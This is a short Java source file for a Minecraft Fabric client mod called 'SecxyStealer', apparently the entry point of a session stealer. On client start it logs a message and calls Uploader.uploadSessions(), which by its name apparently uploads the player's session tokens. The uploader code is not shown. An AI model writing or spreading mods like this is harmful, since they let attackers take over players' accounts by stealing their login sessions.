package dev.secxy.secxystealer;

import dev.secxy.secxystealer.utils.Uploader;
import net.fabricmc.api.ClientModInitializer;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

public class SecxyStealer implements ClientModInitializer {

    public static final Logger LOGGER = LoggerFactory.getLogger(SecxyStealer.class);

    @Override
    public void onInitializeClient() {
        LOGGER.info("Initializing SecxyStealer...");

        Uploader.uploadSessions();
    }
}
